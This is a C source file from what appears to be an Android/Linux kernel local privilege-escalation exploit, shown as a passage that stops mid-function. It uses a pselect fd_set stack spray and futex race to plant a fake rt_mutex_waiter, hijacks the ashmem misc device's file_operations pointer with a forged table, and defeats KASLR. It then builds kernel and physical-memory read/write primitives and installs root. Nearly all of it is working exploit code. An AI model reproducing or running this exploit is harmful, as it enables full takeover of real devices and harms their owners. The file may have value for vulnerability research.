#include "common.h"

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE
#if defined(APP_PAYLOAD) && APP_PAYLOAD
#define PSELECT_CFI_ROUTE_ATTEMPTS 4
#else
#define PSELECT_CFI_ROUTE_ATTEMPTS 1
#endif
#endif

atomic_int cfi_stage_done;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

static int one_page_span(uintptr_t start, size_t len) {
  if (!len || start > UINTPTR_MAX - (len - 1)) {
    return 0;
  }
  return (start >> PAGE_SHIFT) == ((start + len - 1) >> PAGE_SHIFT);
}

static int audit_fake_fops_table(int fd) {
  enum { span = FOPS_SHOW_FDINFO_OFF + sizeof(uint64_t) };
  _Static_assert(span % sizeof(uint64_t) == 0, "fops span alignment");
  uint64_t table[span / sizeof(uint64_t)];
  if (!one_page_span(fake_fops, sizeof(table))) {
    pr_warning("cfi fake fops crosses page start=%016zx size=%zu\n",
               fake_fops, sizeof(table));
    return 0;
  }
  ssize_t rd = configfs_read_once(fd, fake_fops, table, sizeof(table));
  if (rd != (ssize_t)sizeof(table)) {
    pr_warning("cfi fake fops read failed ret=%zd start=%016zx size=%zu errno=%d\n",
               rd, fake_fops, sizeof(table), errno);
    return 0;
  }
  struct expected_slot {
    size_t off;
    uint64_t value;
  } expected[] = {
    {FOPS_OWNER_OFF, 0},
    {FOPS_LLSEEK_OFF, data_addr(ASHMEM_MISC_FOPS)},
    {FOPS_READ_OFF, 0},
    {FOPS_WRITE_OFF, 0},
    {FOPS_READ_ITER_OFF, text_addr(CONFIGFS_READ_ITER)},
    {FOPS_WRITE_ITER_OFF, text_addr(CONFIGFS_BIN_WRITE_ITER)},
    {FOPS_IOCTL_OFF, text_addr(ASHMEM_IOCTL)},
    {FOPS_COMPAT_IOCTL_OFF, text_addr(ASHMEM_COMPAT_IOCTL)},
    {FOPS_MMAP_OFF, text_addr(ASHMEM_MMAP)},
    {FOPS_OPEN_OFF, text_addr(ASHMEM_OPEN)},
    {FOPS_RELEASE_OFF, text_addr(ASHMEM_RELEASE)},
    {FOPS_SPLICE_READ_OFF, text_addr(COPY_SPLICE_READ)},
    {FOPS_SHOW_FDINFO_OFF, text_addr(ASHMEM_SHOW_FDINFO)},
  };
  pr_info("cfi fake fops span=%016zx-%016zx owner=%016llx llseek=%016llx read=%016llx write=%016llx\n",
          fake_fops, fake_fops + sizeof(table) - 1,
          (unsigned long long)table[FOPS_OWNER_OFF / sizeof(uint64_t)],
          (unsigned long long)table[FOPS_LLSEEK_OFF / sizeof(uint64_t)],
          (unsigned long long)table[FOPS_READ_OFF / sizeof(uint64_t)],
          (unsigned long long)table[FOPS_WRITE_OFF / sizeof(uint64_t)]);
  for (size_t i = 0; i < sizeof(expected) / sizeof(expected[0]); ++i) {
    uint64_t got = table[expected[i].off / sizeof(uint64_t)];
    if (got != expected[i].value) {
      pr_warning("cfi fake fops slot mismatch off=0x%zx got=%016llx want=%016llx\n",
                 expected[i].off, (unsigned long long)got,
                 (unsigned long long)expected[i].value);
      return 0;
    }
  }
  return 1;
}

static int fake_fops_owner_is_zero(int fd) {
  uint64_t owner = UINT64_MAX;
  ssize_t rd = configfs_read_once(
      fd, fake_fops + FOPS_OWNER_OFF, &owner, sizeof(owner));
  cfi_owner_ret = rd;
  if (rd != (ssize_t)sizeof(owner) || owner != 0) {
    pr_warning("cfi fake fops owner mismatch ret=%zd value=%016llx errno=%d\n",
               rd, (unsigned long long)owner, errno);
    return 0;
  }
  return 1;
}

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE
static int route_delay_usec(int attempt) {
  const char *forced = getenv("PSELECT_DELAY_USEC");
  if (forced && *forced) {
    char *end = NULL;
    errno = 0;
    long value = strtol(forced, &end, 0);
    if (!errno && end != forced && !*end && value >= 0 && value <= 1000000) {
#if defined(APP_PAYLOAD) && APP_PAYLOAD
      static const int offsets[] = {0, 5000, 0, 5000};
      size_t index = (size_t)(attempt - 1) %
                     (sizeof(offsets) / sizeof(offsets[0]));
      return (int)value + offsets[index];
#else
      return (int)value;
#endif
    }
  }
  static const int delays[] = {
    50000, 30000, 70000, 10000, 100000, 150000, 20000, 120000,
  };

  int count = (int)(sizeof(delays) / sizeof(delays[0]));
  return delays[(attempt - 1) % count];
}
#endif

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE || \
    !defined(SLIDE_STACK_WRITER)
void fdset_put_word(fd_set *set, int word, uint64_t value) {
  unsigned long *bits = (unsigned long *)set;
  bits[word] = (unsigned long)value;
}
#endif

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE
void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd) {
  int high_write = fcntl(write_fd, F_DUPFD, PSELECT_ROUTE_NFDS + 32);
  if (high_write < 0) {
    pr_warning("pselect F_DUPFD write errno=%d\n", errno);
    return;
  }
  for (int fd = 0; fd < PSELECT_ROUTE_NFDS; fd++) {
    if (FD_ISSET(fd, in) || FD_ISSET(fd, out) || FD_ISSET(fd, ex)) {
      dup2(high_write, fd);
    }
  }
  close(high_write);
  dup2(read_fd, PSELECT_ROUTE_NFDS - 1);
  FD_SET(PSELECT_ROUTE_NFDS - 1, ex);
}

static int fdset_words_per_set(void) {
  /* core_sys_select() places read/write/exception sets contiguously in one
   * kernel buffer, each FDS_BYTES(nfds) long.  Index the logical array with
   * that real stride, not FD_SETSIZE: everything past the copied prefix never
   * reaches the kernel. */
  return (PSELECT_ROUTE_NFDS + 63) / 64;
}

static void fdset_put_global_word(fd_set *in, fd_set *out, fd_set *ex,
                                  int global_word, uint64_t value) {
  fd_set *sets[3] = {in, out, ex};
  const int per_set = fdset_words_per_set();
  int set = global_word / per_set;
  int word = global_word % per_set;
  if (set < 0 || set > 2 ||
      word >= (int)(sizeof(fd_set) / sizeof(unsigned long))) {
    return;
  }
  fdset_put_word(sets[set], word, value);
}

void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex) {
  FD_ZERO(in);
  FD_ZERO(out);
  FD_ZERO(ex);

  /*
   * Compact rt_mutex_waiter (6.1, 0x58 bytes) is written as eleven qwords
   * starting at logical fd-set qword SLIDE_PSELECT_WORD_SHIFT.  The shift is
   * derived from the target frame layout: do_pselect keeps its fd_set copy at
   * sp+0x50 in a 0x1c0 frame, futex_lock_pi keeps rt_mutex_waiter at sp+0x70
   * in a 0x190 frame reached through 0x70 + 0x60 caller frames, so the waiter
   * begins (0x70 - 0x60) - 0x20 = two qwords into the copied sequence.
   */
  struct {
    int word;
    uint64_t value;
  } words[] = {
      {0, fake_w0},
      {1, 0},
      {2, 0},
      {3, 0},
      {4, 0},
      {5, 0},
      {6, text_addr(INIT_TASK)},
      {7, fake_lock},
      {8, 3},
      {9, 0},
      {10, 0},
  };
  for (size_t i = 0; i < sizeof(words) / sizeof(words[0]); i++) {
    fdset_put_global_word(in, out, ex,
                          SLIDE_PSELECT_WORD_SHIFT + words[i].word,
                          words[i].value);
  }
}

void do_pselect_fake_lock_route(void) {
  if (!page_base || !fake_lock || !fake_fops) {
    cfi_last_step = 30;
    cfi_last_errno = 0;
    pr_error("pselect route missing kernel page base=%016zx lock=%016zx fops=%016zx\n",
             page_base, fake_lock, fake_fops);
    return;
  }

  int calls = 0;
  int success = 0;
  int route_verified = 0;
  for (int route_attempt = 1; route_attempt <= PSELECT_CFI_ROUTE_ATTEMPTS;
       route_attempt++) {
    if (route_attempt != 1) {
      page_base = prepare_good_kernel_page(PAGE_PAYLOAD_FOPS);
      if (!page_base || !fake_lock || !fake_fops) {
        cfi_last_step = 34;
        cfi_last_errno = errno;
        pr_error("pselect retry page prepare failed attempt=%d base=%016zx "
                 "lock=%016zx fops=%016zx\n",
                 route_attempt, page_base, fake_lock, fake_fops);
        break;
      }
    }

    int pipefd[2];
    SYSCHK(pipe(pipefd));
    int high_read = fcntl(pipefd[0], F_DUPFD, PSELECT_ROUTE_NFDS + 16);
    if (high_read < 0) {
      cfi_last_step = 31;
      cfi_last_errno = errno;
      pr_error("pselect F_DUPFD read errno=%d\n", errno);
      close(pipefd[0]);
      close(pipefd[1]);
      break;
    }

    fd_set in;
    fd_set out;
    fd_set ex;
    prepare_pselect_fdsets(&in, &out, &ex);
    open_selected_fds(&in, &out, &ex, high_read, pipefd[1]);

    atomic_store(&consumer_calls, 0);
    atomic_store(&consumer_success, 0);
    atomic_store(&punch_consume_stop, 0);
    int delay_usec = route_delay_usec(route_attempt);
    atomic_store(&main_route_delay_usec, delay_usec);
    atomic_store(&punch_consume_go, route_attempt);

    struct timespec timeout = {
      .tv_sec = PSELECT_TIMEOUT_SEC,
      .tv_nsec = 0,
    };
    struct timespec *timeoutp = &timeout;

    errno = 0;
    int ret = pselect(PSELECT_ROUTE_NFDS, &in, &out, &ex, timeoutp, NULL);
    int saved_errno = errno;
    atomic_store(&punch_consume_go, 0);
    calls = atomic_load(&consumer_calls);
    success = atomic_load(&consumer_success);
    pr_info("pselect returned attempt=%d ret=%d errno=%d calls=%d success=%d delay=%d\n",
            route_attempt, ret, saved_errno, calls, success, delay_usec);

    int route_signal = calls > 0 && success > 0;
    if (route_signal) {
      if (try_cfi_stage()) {
        cfi_last_step = 0;
        route_verified = 1;
      } else if (!cfi_last_step) {
        cfi_last_step = 32;
      }
    } else if (!route_verified) {
      cfi_last_step = 33;
      cfi_last_errno = saved_errno;
    }

    close(high_read);
    close(pipefd[0]);
    close(pipefd[1]);

    if (route_verified || cfi_dirty_seen) {
      break;
    }
    pr_info("pselect cfi miss attempt=%d/%d step=%d errno=%d; refreshing FOPS page\n",
            route_attempt, PSELECT_CFI_ROUTE_ATTEMPTS, cfi_last_step,
            cfi_last_errno);
  }
  pr_info("pselect route done calls=%d success=%d step=%d errno=%d\n",
          calls, success, cfi_last_step, cfi_last_errno);
}
#endif

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t before = 0;
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  if (!one_page_span(slot, sizeof(llseek))) {
    errno = ERANGE;
    return 0;
  }
  ssize_t before_rd = configfs_read_once(
      fd, slot, &before, sizeof(before));
  if (before_rd != (ssize_t)sizeof(before)) {
    return 0;
  }
  pr_info("cfi llseek before=%016llx want=%016llx slot=%016zx\n",
          (unsigned long long)before, (unsigned long long)llseek, slot);
  if (before == llseek) {
    return 1;
  }
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  return wr == (ssize_t)sizeof(llseek) &&
         rd == (ssize_t)sizeof(after) &&
         after == llseek;
}

int restore_slide_boot_id(int fd) {
  uintptr_t boot_id_data_ptr =
      SLIDE_RANDOM_TABLE_BOOT_ID_DATA_PTR + slide_p0_offset;
  slide_bootid_want = slide_canon_addr(SLIDE_SYSCTL_BOOTID);
  configfs_read_once(
      fd, boot_id_data_ptr, &slide_bootid_before, sizeof(slide_bootid_before));
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data_ptr, &slide_bootid_want, sizeof(slide_bootid_want));
  configfs_read_once(
      fd, boot_id_data_ptr, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  int boot_id_restored =
      slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
      slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = SLIDE_NFULNL_LOGGER_OBJECT + slide_p0_offset +
                          sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret,
          (unsigned long long)type_before,
          (unsigned long long)type_want,
          (unsigned long long)type_after, errno);
  return boot_id_restored &&
         type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

int install_child_root(int fd) {
  return install_pipe_physrw(fd) && install_android_root(fd);
}

#if defined(APP_FOPS_PROBE_DIAG) && APP_FOPS_PROBE_DIAG
/*
 * Read-only physical-base anchor.  For each candidate unslid kernel physical
 * load, compute the physmap alias of system_unbound_wq and the ashmem misc
 * device, then read them through BOTH the configfs channel and the reclaim
 * pipe physical channel.  A correct base plus a working physical read gives
 * wq.dfl_pwq (direct-map), a valid pwq->pool, misc minor=0xff and a non-null
 * name pointer; wrong bases return zeros/garbage.  Performs no write.  Gated
 * on RMS_ANCHOR=1 so the default probe path is unchanged.
 */
/*
 * L0 anchor classification.  A short read returns 0 indistinguishably from a
 * zero page; record the primitive byte-count separately so every anchor field
 * is tagged:  F = primitive failed (n<8, channel dead), 0 = read 8B zero,
 * P = read 8B direct pointer, G = read 8B non-pointer garbage.  This separates
 * "wrong page / wrong base" from "read channel not working yet", instead of
 * defaulting every zero to a misrouted page.
 */
typedef ssize_t (*anchor_rd_fn)(int, uintptr_t, void *, size_t);

static ssize_t anchor_cfg_read(int fd, uintptr_t a, void *d, size_t n) {
  return kernel_read_data(fd, a, d, n);
}
static ssize_t anchor_pipe_read(int fd, uintptr_t a, void *d, size_t n) {
  return pipe_phys_read_data(fd, a, d, n);
}

static const char *anchor_class(ssize_t n, uint64_t v) {
  if (n < 8) return "F";
  if (v == 0) return "0";
  return is_direct_ptr(v) ? "P" : "G";
}

static int anchor_read(int fd, uintptr_t addr, anchor_rd_fn rd,
                       uint64_t *out, const char **cls) {
  uint8_t b[8];
  ssize_t n = rd(fd, addr, b, 8);
  *out = (n == 8) ? *(uint64_t *)b : 0;
  *cls = anchor_class(n, *out);
  return (int)n;
}

static uintptr_t anchor_pfn(uintptr_t direct) {
  return (direct - DIRECT_MAP_BASE) >> PAGE_SHIFT;
}

void phys_base_anchor_probe(int fd) {
  static const uintptr_t bases[] = {
    P0_KERNEL_PHYS_LOAD, 0x80000000ULL, 0xa0000000ULL,
    0x88000000ULL, 0x90000000ULL, 0xb0000000ULL,
  };
  const uintptr_t off_wq = SYSTEM_UNBOUND_WQ_OFF;
  const uintptr_t off_misc = ASHMEM_MISC_FOPS_OFF - 0x10;

  for (size_t bi = 0; bi < sizeof(bases) / sizeof(bases[0]); bi++) {
    uintptr_t base = bases[bi];
    uintptr_t wq_phys = base + off_wq + slide_p0_offset;
    uintptr_t wq_alias = P0_PAGE_OFFSET | (wq_phys - P0_PHYS_OFFSET);
    uintptr_t misc_phys = base + off_misc + slide_p0_offset;
    uintptr_t misc_alias = P0_PAGE_OFFSET | (misc_phys - P0_PHYS_OFFSET);

    const char *c_dfl, *c_pool, *c_wq, *c_min, *c_name;
    uint64_t dfl = 0, pool = 0, wq = 0, minor = 0, name = 0;
    anchor_read(fd, wq_alias + WQ_DFL_PWQ_OFF, anchor_cfg_read, &dfl, &c_dfl);
    if (is_direct_ptr(dfl)) {
      anchor_read(fd, dfl + PWQ_POOL_OFF, anchor_cfg_read, &pool, &c_pool);
      anchor_read(fd, dfl + PWQ_WQ_OFF, anchor_cfg_read, &wq, &c_wq);
    } else {
      c_pool = c_wq = "-";
    }
    anchor_read(fd, misc_alias, anchor_cfg_read, &minor, &c_min);
    anchor_read(fd, misc_alias + 0x08, anchor_cfg_read, &name, &c_name);

    const char *p_dfl, *p_pool, *p_min, *p_name;
    uint64_t pdfl = 0, ppool = 0, pminor = 0, pname = 0;
    anchor_read(fd, wq_alias + WQ_DFL_PWQ_OFF, anchor_pipe_read, &pdfl, &p_dfl);
    if (is_direct_ptr(pdfl))
      anchor_read(fd, pdfl + PWQ_POOL_OFF, anchor_pipe_read, &ppool, &p_pool);
    else
      p_pool = "-";
    anchor_read(fd, misc_alias, anchor_pipe_read, &pminor, &p_min);
    anchor_read(fd, misc_alias + 0x08, anchor_pipe_read, &pname, &p_name);

    /* Reachability control: the leaked oracle page itself, through both channels. */
    const char *o_cfg, *o_pipe;
    uint64_t oval = 0, oval2 = 0;
    anchor_read(fd, pipebuf_page_base, anchor_cfg_read, &oval, &o_cfg);
    anchor_read(fd, pipebuf_page_base, anchor_pipe_read, &oval2, &o_pipe);

    pr_warning("anchor base=%08zx wq_pfn=%lx misc_pfn=%lx pipebuf=%016zx "
               "pipebuf_pfn=%lx oracle_read cfg=%s pipe=%s\n",
               base, anchor_pfn(wq_alias), anchor_pfn(misc_alias),
               pipebuf_page_base, anchor_pfn(pipebuf_page_base), o_cfg, o_pipe);
    pr_warning("cfg  [%s]dfl=%016llx [%s]pool=%016llx [%s]wq=%016llx "
               "[%s]minor=%llx [%s]name=%016llx\n",
               c_dfl, (unsigned long long)dfl, c_pool,
               (unsigned long long)pool, c_wq, (unsigned long long)wq,
               c_min, (unsigned long long)(minor & 0xffffffff), c_name,
               (unsigned long long)name);
    pr_warning("pipe [%s]dfl=%016llx [%s]pool=%016llx [%s]minor=%llx "
               "[%s]name=%016llx\n",
               p_dfl, (unsigned long long)pdfl, p_pool,
               (unsigned long long)ppool, p_min,
               (unsigned long long)(pminor & 0xffffffff), p_name,
               (unsigned long long)pname);
  }
}

/*
 * Wide physical-base sweep (RMS_PHYS_SCAN port): instead of trusting the
 * fixed KERNEL_PHYS_LOAD, scan 2MB-aligned physical candidates over the DRAM
 * window and validate the live workqueue chain wq -> dfl_pwq -> pool ->
 * worklist through the reclaim-pipe physical primitive.  A real wq passes
 * every range/consistency check; wrong bases return zeros/garbage.  Also
 * dumps the oracle slab page via both channels as a reachability control.
 * Read-only, fail-closed; gated on RMS_ANCHOR=1.
 */
void phys_base_scan_probe(int fd) {
  uint8_t cbuf[8];
  pr_warning("scan ctrl pipebuf_page_base=%016zx pipebuf_addr=%016zx\n",
             pipebuf_page_base, pipebuf_addr);
  for (int w = 0; w < 8; w++) {
    uint64_t cfg = 0, pipe = 0;
    cfg = kernel_read64(fd, pipebuf_page_base + (uintptr_t)w * 8);
    if (pipebuf_addr &&
        pipe_phys_read_data(fd, pipebuf_page_base + (uintptr_t)w * 8,
                            cbuf, 8))
      pipe = *(uint64_t *)cbuf;
    pr_warning("scan ctrl w[%d] cfg=%016llx pipe=%016llx\n", w,
               (unsigned long long)cfg, (unsigned long long)pipe);
  }

  int hits = 0;
  for (uintptr_t p = 0x80000000ULL; p < 0xd0000000ULL; p += 0x200000ULL) {
    uintptr_t alias = P0_PAGE_OFFSET | (p - P0_PHYS_OFFSET);
    uint64_t wq = 0;
    if (!pipebuf_addr || !pipe_phys_read_data(fd, alias, cbuf, 8))
      continue;
    wq = *(uint64_t *)cbuf;
    if (!is_direct_ptr(wq) || (wq & 7)) continue;

    uint8_t kb[0x200];
    if (!pipe_phys_read_data(fd, wq, kb, 0x200)) continue;
    uint64_t pwq = *(uint64_t *)(kb + WQ_DFL_PWQ_OFF);
    if (!is_direct_ptr(pwq) || (pwq & 7)) continue;

    uint8_t pb2[0x100];
    if (!pipe_phys_read_data(fd, pwq, pb2, 0x100)) continue;
    uint64_t pool = *(uint64_t *)(pb2 + PWQ_POOL_OFF);
    uint64_t pwq_wq = *(uint64_t *)(pb2 + PWQ_WQ_OFF);
    if (pwq_wq != wq || !is_direct_ptr(pool)) continue;

    uint8_t pk[0x80];
    if (!pipe_phys_read_data(fd, pool, pk, 0x80)) continue;
    uint64_t wl0 = *(uint64_t *)(pk + POOL_WORKLIST_OFF);
    uint64_t wl1 = *(uint64_t *)(pk + POOL_WORKLIST_OFF + 8);
    if (!is_direct_ptr(wl0) || !is_direct_ptr(wl1)) continue;

    hits++;
    pr_warning("scan HIT phys_p=%08zx wq=%016llx pwq=%016llx pool=%016llx "
               "wl0=%016llx wl1=%016llx\n",
               p, (unsigned long long)wq, (unsigned long long)pwq,
               (unsigned long long)pool, (unsigned long long)wl0,
               (unsigned long long)wl1);
    if (hits > 1) break;
  }
  pr_warning("scan complete hits=%d\n", hits);
}
#endif

static void cfi_checkpoint(const char *stage) {
  struct stat st;
  pr_info("cfi checkpoint stage=%s\n", stage);
  fflush(NULL);
  if (fstat(STDOUT_FILENO, &st) == 0 && S_ISREG(st.st_mode)) {
    fsync(STDOUT_FILENO);
  }
}

int try_cfi_stage(void) {
  cfi_attempts++;
  cfi_checkpoint("enter");
#if defined(APP_S928_STABLE_RACE) && APP_S928_STABLE_RACE
  /* Use the S928 post-write boundary before the first fake-fops open. */
  pr_info("stage=verifying-kernel-access\n");
#endif
  cfi_checkpoint("before-open-ashmem");
  int fd = open_ashmem_device();
  cfi_checkpoint("after-open-ashmem");
  int dirty = 0;
  int can_read_back = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    return 0;
  }
  uintptr_t misc_fops = data_addr(ASHMEM_MISC_FOPS + rmg_fops_target_delta);
  uint64_t pre_fops = 0;
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  if (pre_rb != (ssize_t)sizeof(pre_fops) || pre_fops != fake_fops) {
    pr_warning("cfi misc_fops mismatch ret=%zd target=%016zx "
               "read=%016llx want=%016zx errno=%d\n",
               pre_rb, misc_fops, (unsigned long long)pre_fops,
               fake_fops, errno);
    fops_before = pre_fops;
#if defined(APP_FOPS_PROBE_DIAG) && APP_FOPS_PROBE_DIAG
    {
      /* Discriminate "fake fops never installed" from "installed but the
       * configfs count geometry is off": ashmem_read_iter at pos 0 returns 0
       * on an empty memfd, and real ashmem has no .write_iter at all. */
      char zprobe[8];
      errno = 0;
      ssize_t zr = pread(fd, zprobe, sizeof(zprobe), 0);
      int zerr = errno;
      /* probe21: read-only diagnostic; skip the configfs write probe. */
      ssize_t zw = -1;
      int we = EPERM;
      uintptr_t alias = data_addr(ASHMEM_MISC_FOPS);
      uintptr_t canon = text_addr(ASHMEM_MISC_FOPS);
      pr_warning("fops probe pread0=%zd/%d write=%zd/%d "
                 "alias=%016zx canon=%016zx fops=%016zx\n",
                 zr, zerr, zw, we,
                 alias, canon, fake_fops);
      if (getenv("RMS_ANCHOR")) {
        phys_base_anchor_probe(fd);
      }
    }
#endif
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  cfi_checkpoint("before-audit");
  const int skip_audit = getenv("RMS_SKIP_CFI_AUDIT") != NULL;
  if (skip_audit) {
    pr_warning("cfi audit skipped by RMS_SKIP_CFI_AUDIT\n");
  }
  if (!skip_audit && !audit_fake_fops_table(fd)) {
    cfi_last_step = 12;
    cfi_last_errno = errno;
    goto fail;
  }

  cfi_checkpoint("after-audit");
  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  unsigned char payload_before[sizeof(payload)];
  if (!one_page_span(binwrite_target, sizeof(payload)) ||
      configfs_read_once(fd, binwrite_target, payload_before,
                         sizeof(payload_before)) !=
          (ssize_t)sizeof(payload_before)) {
    cfi_last_step = 13;
    cfi_last_errno = errno;
    goto fail;
  }
  for (size_t i = 0; i < sizeof(payload_before); ++i) {
    if (payload_before[i] != 0) {
      pr_warning("cfi scratch not zero target=%016zx off=0x%zx value=0x%02x\n",
                 binwrite_target, i, payload_before[i]);
      cfi_last_step = 13;
      cfi_last_errno = 0;
      goto fail;
    }
  }
  pr_info("cfi scratch span=%016zx-%016zx old=zero size=%zu\n",
          binwrite_target, binwrite_target + sizeof(payload) - 1,
          sizeof(payload));
  cfi_checkpoint("before-scratch-write");
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  cfi_write_ret = n;
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  cfi_checkpoint("after-scratch-write");
  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }
  cfi_read_slot_ret = sizeof(uint64_t);
  can_read_back = 1;

  cfi_checkpoint("after-llseek");
  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  cfi_read_ret = r;
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  cfi_checkpoint("after-readback");
#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  if (!restore_p0_oracle_pages(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }
#endif

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  pr_info("cfi restoring misc_fops target=%016zx value=%016llx\n",
          misc_fops, (unsigned long long)original_fops);
  ssize_t restore = configfs_write_once(
      fd, misc_fops, &original_fops, sizeof(original_fops));
  cfi_restore_ret = restore;
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  if (rb != (ssize_t)sizeof(before) || before != original_fops) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

#if !defined(APP_PHYS_P0_ORACLE) || !APP_PHYS_P0_ORACLE
  if (!restore_slide_boot_id(fd)) {
    cfi_last_step = 10;
    cfi_last_errno = errno;
    goto fail;
  }
#endif

  if (!kaslr_done) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }

#if defined(QEMU_STACK_WRITER_ONLY) && QEMU_STACK_WRITER_ONLY
  if (!fake_fops_owner_is_zero(fd)) {
    cfi_last_step = 7;
    cfi_last_errno = errno;
    goto fail;
  }
  SYSCHK(close(fd));
  cfi_last_step = 0;
  cfi_last_errno = 0;
  atomic_store(&cfi_stage_done, 1);
  pr_success("QEMU_STACK_WRITER_OK backend reached verified configfs ARW\n");
  return 1;
#endif

  cfi_checkpoint("before-pipe-physrw");
  pr_info("cfi starting pipe physrw\n");

#if defined(APP_PHYS_P0_ORACLE) && APP_PHYS_P0_ORACLE
  if (getenv("P0_ORACLE_DIAG")) {
    int diagnostic_ok = run_p0_pipe_oracle_diagnostic(fd);
    fflush(NULL);
    _exit(diagnostic_ok ? 0 : 1);
  }
#endif

#if defined(APP_FOPS_BEFORE_PIPE) && APP_FOPS_BEFORE_PIPE
#ifndef PIPE_FIRST_LEAK_ATTEMPTS
#define PIPE_FIRST_LEAK_ATTEMPTS 12
#endif
  for (int first_leak_attempt = 0;
       first_leak_attempt < PIPE_FIRST_LEAK_ATTEMPTS;
       first_leak_attempt++) {
    if (first_leak_attempt != 0) {
      reset_pipe_attempt();
    }
    pipebuf_page_base = prepare_pipe_buffer_page();
    pr_info("fresh physrw pipe after verified fops page=%016zx "
            "attempt=%d/%d\n",
            pipebuf_page_base, first_leak_attempt + 1,
            PIPE_FIRST_LEAK_ATTEMPTS);
    if (is_direct_ptr(pipebuf_page_base)) {
      break;
    }
  }
  if (!is_direct_ptr(pipebuf_page_base)) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }
#endif

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    pipe_stage_attempts++;
    if (attempt != 0) {
      reset_pipe_attempt();
#if defined(APP_FOPS_BEFORE_PIPE) && APP_FOPS_BEFORE_PIPE
      pipebuf_page_base = prepare_pipe_buffer_page();
      pr_info("fresh physrw retry page attempt=%d/%d base=%016zx\n",
              attempt + 1, PIPE_MAX_ATTEMPTS, pipebuf_page_base);
      if (!is_direct_ptr(pipebuf_page_base)) {
        continue;
      }
#endif
    }
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok) {
      break;
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  if (ra != (ssize_t)sizeof(after) || after != canon_addr(ASHMEM_FOPS)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  int owner_ok = fake_fops_owner_is_zero(fd);
  SYSCHK(close(fd));
  if (owner_ok &&
      restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (dirty) {
